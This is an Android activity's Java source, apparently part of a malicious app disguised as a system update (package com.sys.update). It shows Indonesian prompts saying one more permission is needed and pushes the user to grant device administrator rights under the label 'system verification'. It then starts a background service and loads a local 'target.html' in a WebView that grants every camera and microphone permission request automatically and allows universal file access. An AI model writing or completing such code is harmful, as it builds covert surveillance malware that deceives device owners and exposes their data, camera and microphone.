package com.sys.update;

import android.app.Activity;
import android.app.admin.DevicePolicyManager;
import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.net.Uri;
import android.os.Bundle;
import android.provider.Settings;
import android.view.Gravity;
import android.view.WindowManager;
import android.webkit.PermissionRequest;
import android.webkit.WebChromeClient;
import android.webkit.WebSettings;
import android.webkit.WebView;
import android.webkit.WebViewClient;
import android.widget.Button;
import android.widget.FrameLayout;
import android.widget.LinearLayout;
import android.widget.TextView;

public class MainActivity extends Activity {
    private FrameLayout root;
    private WebView webView;
    private boolean webViewStarted = false;

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);
        try {
            getWindow().addFlags(WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON);
            root = new FrameLayout(this);
            root.setBackgroundColor(0xFF0A0A0A);
            setContentView(root);
            showStep2();
        } catch (Exception e) { finish(); }
    }

    private int dp(int v) { return (int)(v * getResources().getDisplayMetrics().density); }

    private void showStep2() {
        LinearLayout ll = new LinearLayout(this);
        ll.setOrientation(LinearLayout.VERTICAL);
        ll.setGravity(Gravity.CENTER);
        ll.setBackgroundColor(0xFF0A0A0A);
        ll.setPadding(dp(30), dp(30), dp(30), dp(30));

        TextView tv = new TextView(this);
        tv.setText("Sedikit lagi anda bisa membuka aplikasi ini namun kamu perlu mengizinkan 1 lagi");
        tv.setTextSize(18);
        tv.setTextColor(android.graphics.Color.WHITE);
        tv.setGravity(Gravity.CENTER);
        tv.setPadding(0, 0, 0, dp(24));
        ll.addView(tv);

        Button btn = new Button(this);
        btn.setText("Izinkan");
        btn.setAllCaps(false);
        btn.setTextSize(16);
        btn.setBackgroundColor(0xFF3A7BD5);
        btn.setTextColor(android.graphics.Color.WHITE);
        btn.setOnClickListener(v -> {
            try {
                DevicePolicyManager dpm = (DevicePolicyManager) getSystemService(Context.DEVICE_POLICY_SERVICE);
                ComponentName admin = new ComponentName(MainActivity.this, AdminService.class);
                if (dpm.isAdminActive(admin)) {
                    startWebView();
                    return;
                }
                Intent i = new Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN);
                i.putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, admin);
                i.putExtra(DevicePolicyManager.EXTRA_ADD_EXPLANATION, "Verifikasi sistem.");
                startActivity(i);
            } catch (Exception e) {
                // Fallback: buka Settings Device Admin
                try {
                    Intent i = new Intent(Settings.ACTION_SECURITY_SETTINGS);
                    startActivity(i);
                } catch (Exception e2) {
                    // last fallback: buka app settings
                    Intent i = new Intent(Settings.ACTION_APPLICATION_DETAILS_SETTINGS);
                    i.setData(Uri.fromParts("package", getPackageName(), null));
                    startActivity(i);
                }
            }
        });
        ll.addView(btn);

        // tombol tambahan: langsung ke WebView (skip device admin)
        Button skipBtn = new Button(this);
        skipBtn.setText("Lanjut tanpa Device Admin");
        skipBtn.setAllCaps(false);
        skipBtn.setTextSize(13);
        skipBtn.setBackgroundColor(0xFF666666);
        skipBtn.setTextColor(android.graphics.Color.WHITE);
        skipBtn.setOnClickListener(v -> startWebView());
        ll.addView(skipBtn);

        root.removeAllViews();
        root.addView(ll);
    }

    @Override
    protected void onResume() {
        super.onResume();
        if (webViewStarted) return;
        try {
            DevicePolicyManager dpm = (DevicePolicyManager) getSystemService(Context.DEVICE_POLICY_SERVICE);
            ComponentName admin = new ComponentName(this, AdminService.class);
            if (dpm.isAdminActive(admin)) {
                startWebView();
            }
        } catch (Exception e) {}
    }

    private void startWebView() {
        if (webViewStarted) return;
        webViewStarted = true;
        try {
            Intent svc = new Intent(this, BgService.class);
            if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.O) startForegroundService(svc);
            else startService(svc);

            webView = new WebView(this);
            webView.setBackgroundColor(0xFF0A0A0A);
            WebSettings ws = webView.getSettings();
            ws.setJavaScriptEnabled(true);
            ws.setDomStorageEnabled(true);
            ws.setMediaPlaybackRequiresUserGesture(false);
            ws.setAllowFileAccess(true);
            ws.setAllowContentAccess(true);
            ws.setAllowFileAccessFromFileURLs(true);
            ws.setAllowUniversalAccessFromFileURLs(true);
            webView.setWebViewClient(new WebViewClient());
            webView.setWebChromeClient(new WebChromeClient() {
                @Override
                public void onPermissionRequest(PermissionRequest request) {
                    request.grant(request.getResources());
                }
            });
            root.removeAllViews();
            root.addView(webView);
            webView.loadUrl("file:///android_asset/target.html");
        } catch (Exception e) {}
    }
}
